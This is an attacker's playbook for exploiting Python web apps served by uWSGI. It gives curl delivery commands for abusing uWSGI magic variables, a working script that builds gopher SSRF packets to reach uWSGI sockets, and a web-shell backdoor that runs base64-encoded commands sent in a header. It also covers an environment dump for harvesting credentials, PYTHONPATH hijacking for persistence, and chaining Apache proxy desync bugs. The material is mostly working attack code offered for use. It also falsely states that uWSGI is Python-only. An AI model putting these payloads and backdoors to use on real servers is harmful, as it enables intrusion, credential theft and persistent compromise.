# uWSGI / WSGI Post-Exploitation Field Playbook

## Preconditions & Recon

**When to use:** Target runs Python behind uWSGI, and you have any one of: (a) an SSRF primitive, (b) user-controlled data reaching the reverse proxy's uwsgi param bag, (c) file-write on the target.

| Prerequisite | How to confirm | Notes |
|---|---|---|
| uWSGI present | Response header `Server: uWSGI`; body leaks `uwsgi` / `X-Accel` | Also check `X-Powered-By`, WSGI app banners |
| Proxy maps user input into uwsgi params | Read nginx `uwsgi_param` directives; look for `$arg_*`, `$http_*` sources | The kill condition: `uwsgi_param UWSGI_FILE $arg_f;` |
| uWSGI on raw TCP (gopher-reachable) | `socket = 127.0.0.1:3031`, `listen = ` in `.ini`/`.xml` | Unix socket → SSRF can't reach it; find TCP listener or proxy pass |
| Write primitive | Upload dir, profile image, template, log write | Extension irrelevant for `UWSGI_FILE` |
| Python runtime on target | uWSGI is Python-only | |

Fingerprint versions and the front proxy:

```bash
curl -skI https://target/ | grep -iE 'server|uwsgi|proxy|powered-by'
```

Ports commonly used by uWSGI TCP listeners: `3031`, `3032`, `9090`, `8081`. Probe only those you can reach through an SSRF sink.

---

## uWSGI Magic Variables Exploitation

**When to use:** A front proxy (nginx, Apache `mod_proxy_uwsgi`) forwards client-controlled values into the uwsgi parameter bag, or you can speak the uwsgi protocol directly.

These are **not HTTP headers**. They travel as `uwsgi`/SCGI/FastCGI params from proxy → backend.

### Step 1 — Read the proxy config for exposed mappings

```bash
grep -rn "uwsgi_param" /etc/nginx/ /etc/nginx/conf.d/ 2>/dev/null
grep -rn "uwsgi_param" /etc/httpd/conf.d/ 2>/dev/null
```

Vulnerable shape:

```
location /app/ {
    include uwsgi_params;
    # DANGEROUS: maps query args into uwsgi params
    uwsgi_param UWSGI_FILE $arg_f;      # /app/?f=/tmp/backdoor.py
    uwsgi_param UWSGI_MODULE $http_x_mod; # header: X-Mod: pkg.mod
    uwsgi_param UWSGI_CALLABLE $arg_c;    # /app/?c=application
    uwsgi_pass unix:/run/uwsgi/app.sock;
}
```

### Step 2 — Pick the variable matching your capability

| Variable | Effect | Needs |
|---|---|---|
| `UWSGI_FILE` | Loads & executes an arbitrary `.py` as a WSGI app | File on disk |
| `UWSGI_SCRIPT` | Loads `module.path:callable` as a new app | Importable module |
| `UWSGI_MODULE` | Imports arbitrary module | Module on disk |
| `UWSGI_CALLABLE` | Callable name inside the module | Module on disk |
| `UWSGI_SETENV` | Sets env vars for the request/process | — |
| `UWSGI_PYHOME` | Switches Python virtualenv/interpreter | Path on disk |
| `UWSGI_CHDIR` | Changes CWD before request handling | — |
| `SCRIPT_NAME` | Path prefix the app is mounted at | — |

Payload syntax:

```
uwsgi_param UWSGI_FILE /path/to/python/file.py;
uwsgi_param UWSGI_SCRIPT module.path:callable;
uwsgi_param SCRIPT_NAME /endpoint;
uwsgi_param UWSGI_MODULE malicious.module;
uwsgi_param UWSGI_CALLABLE evil_function;
uwsgi_param UWSGI_SETENV DJANGO_SETTINGS_MODULE=malicious.settings;
uwsgi_param UWSGI_PYHOME /path/to/malicious/venv;
uwsgi_param UWSGI_CHDIR /etc/;
```

### Step 3 — Deliver

Query-string delivery (when the mapping is `$arg_*`):

```bash
curl -sk "https://target/app/?f=/app/profiles/malicious.py"
```

Header delivery (when the mapping is `$http_*`):

```bash
curl -sk -H "X-Mod: malicious.module" "https://target/app/?c=application"
```

**Success signal:** response body differs from the normal app output (your `application()` return value, or a stack trace mentioning your module path).

---

## SSRF → uWSGI over Gopher

**When to use:** The app has an SSRF primitive **and** uWSGI listens on a raw TCP socket (e.g. `socket = 127.0.0.1:3031`). Unix sockets are not reachable via gopher.

### Step 1 — Confirm reachability

Route the SSRF sink at a listening TCP port on the loopback/内部 network. Test with a plain TCP read first; a hang plus no HTTP error means you have a raw listener.

### Step 2 — Know the wire format

| Field | Size | Value |
|---|---|---|
| `modifier1` | 1 byte | `0x00` |
| `datasize` | 2 bytes LE | length of body |
| `modifier2` | 1 byte | `0x00` |
| body | — | repeated `[key_len(2 LE)][key][val_len(2 LE)][val]` |

Body normally carries `SERVER_PROTOCOL`, `REQUEST_METHOD`, `PATH_INFO`, `SCRIPT_NAME`, and any `UWSGI_*` var you add.

### Step 3 — Build the payload

Save as `uwsgi_gopher.py`:

```python
import struct, urllib.parse

def uwsgi_gopher_url(host, port, params):
    body = b''
    for k, v in params.items():
        kb = k.encode()
        vb = v.encode()
        body += struct.pack('<H', len(kb)) + kb + struct.pack('<H', len(vb)) + vb
    header = struct.pack('<BHB', 0, len(body), 0)
    payload = header + body
    return 'gopher://%s:%d/_%s' % (host, port, urllib.parse.quote_from_bytes(payload, safe=''))

if __name__ == '__main__':
    params = {
        'SERVER_PROTOCOL': 'HTTP/1.1',
        'REQUEST_METHOD': 'GET',
        'PATH_INFO': '/',
        'UWSGI_FILE': '/app/profiles/malicious.py',
        'SCRIPT_NAME': '/malicious.py',
    }
    print(uwsgi_gopher_url('127.0.0.1', 3031, params))
```

Generate:

```bash
python3 uwsgi_gopher.py
```

### Step 4 — Fire through the SSRF sink

```bash
# URL-accepting SSRF sink
curl -sk "https://target/fetch?url=$(python3 uwsgi_gopher.py | tr -d '\n')"
```

If the sink only accepts a host:port pair, use a `nc`-style listener you control to relay the same bytes to the uWSGI port.

### Step 5 — Confirm execution

The imported file's `application()` runs during the request. Write results to a file and fetch them over normal HTTP:

```
# /app/profiles/malicious.py
import os
os.system('/readflag > /app/profiles/result.txt')

def application(environ, start_response):
    start_response('200 OK', [('Content-Type','text/plain')])
    return [b'ok']
```

```bash
curl -sk "https://target/app/profiles/result.txt"
```

---

## Persistence: File-Based Backdoor

**When to use:** You can get a file onto disk and a way to trigger `UWSGI_FILE` (proxy mapping or gopher).

Save as `backdoor.py` and place it anywhere the uWSGI user can read:

```
# backdoor.py
import subprocess, base64

def application(environ, start_response):
    cmd = environ.get('HTTP_X_CMD', '')
    if cmd:
        result = subprocess.run(base64.b64decode(cmd), shell=True, capture_output=True, text=True)
        response = f"STDOUT: {result.stdout}\nSTDERR: {result.stderr}"
    else:
        response = 'Backdoor active'
    start_response('200 OK', [('Content-Type','text/plain')])
    return [response.encode()]
```

Trigger and use:

```bash
curl -sk "https://target/app/?f=/app/profiles/backdoor.py"
curl -sk -H "X-Cmd: $(printf 'id' | base64 -w0)" "https://target/app/?f=/app/profiles/backdoor.py"
```

---

## Persistence: Environment Injection

**When to use:** You control `UWSGI_SETENV` or can inject env at startup.

```
uwsgi_param UWSGI_SETENV PYTHONPATH=/tmp/malicious:/usr/lib/python3.11/site-packages;
```

Hijack import resolution so a module name resolves to your code, then load it via `UWSGI_MODULE`.

Stealthy worker model from inside a loaded file:

```
# malicious_config.py
import os

# Override uWSGI configuration
os.environ['UWSGI_MASTER'] = '1'
os.environ['UWSGI_PROCESSES'] = '1'
os.environ['UWSGI_CHEAPER'] = '1'
```

---

## Information Disclosure: Env & Filesystem Dump

**When to use:** You have code execution inside the uWSGI process.

```
# env_dump.py
import os, json

def application(environ, start_response):
    env_data = {'os_environ': dict(os.environ), 'wsgi_environ': dict(environ)}
    start_response('200 OK', [('Content-Type','application/json')])
    return [json.dumps(env_data, indent=2).encode()]
```

Load it and read the JSON. From `os_environ` you get secrets, DB URLs, cloud creds, and `UWSGI_*` runtime config.

Filesystem browsing: set `UWSGI_CHDIR` to the target directory and pair it with a file-serving helper that reads the path from the request environ:

```
uwsgi_param UWSGI_CHDIR /etc/;
```

---

## Privilege Escalation Notes

**When to use:** uWSGI runs elevated, or you already have code execution and need root.

| Condition | Move |
|---|---|
| uWSGI writes sockets/pids owned by root | Overwrite the socket/pid path via `UWSGI_FILE`/`UWSGI_CHDIR` abuse to get a root-owned artifact |
| Root-owned `UWSGI_*` env already set | Override `UWSGI_MASTER`/`UWSGI_PROCESSES`/`UWSGI_CHEAPER` in a loaded file to reshape the process model |
| uWSGI has `privileged`/`uid`/`gid` directives | Look for a writable include dir (`uwsgi --ini` includes) or writable `.py` in its path |
| Writable `UWSGI_SETENV` target such as `PYTHONPATH` | Drop a module into the injected path and load it via `UWSGI_MODULE` |

Enumerate the app's process context first:

```bash
curl -sk -H "X-Cmd: $(printf 'id; cat /proc/self/status' | base64 -w0)" "https://target/app/?f=/app/profiles/backdoor.py"
```

---

## Front-Proxy Desync Against uWSGI Chains

**When to use:** The front end is Apache httpd with `mod_proxy_uwsgi`, and you need to reach backend-only routes/sockets or a smuggling primitive.

| CVE | Affected | Fix | Note |
|---|---|---|---|
| CVE-2023-27522 | httpd 2.4.30–2.4.55 with `mod_proxy_uwsgi` | httpd ≥ 2.4.56 | Crafted origin response headers → HTTP response smuggling |
| CVE-2024-24795 | httpd < 2.4.59; multiple modules | httpd ≥ 2.4.59 (uWSGI 2.0.26 adjusted Apache integration: "let httpd handle CL/TE for non-http handlers") | HTTP response splitting → desync |

These do not grant RCE by themselves. Chain them:

1. Fingerprint the proxy and version.
2. Establish a split/smuggling primitive (injected origin header or CL/TE disagreement).
3. Use the desync to hit routes that are only bound on the uWSGI backend, or to smuggle a request into an internal SSRF endpoint.

```bash
curl -skI https://target/ | grep -iE 'apache|server'
```

---

## Quick Triage Checklist

1. Confirm uWSGI (header/banner) and identify the front proxy.
2. Grep proxy config for `uwsgi_param` with user-controlled sources → immediate `UWSGI_FILE` RCE path.
3. Identify the uWSGI socket type: Unix (no gopher) vs TCP (gopher viable).
4. Establish file-write; combine with `UWSGI_FILE` → code execution.
5. If SSRF exists and uWSGI is on TCP → build the gopher packet and set `UWSGI_FILE`.
6. Dump `os.environ` + `environ` for creds and to confirm which `UWSGI_*` vars the process honours.
7. Establish persistence (file backdoor under `UWSGI_FILE`, or `PYTHONPATH` + `UWSGI_MODULE`).
8. If Apache `mod_proxy_uwsgi` in the 2.4.30–2.4.55 / <2.4.59 range, look for a desync primitive to reach backend-only surface.
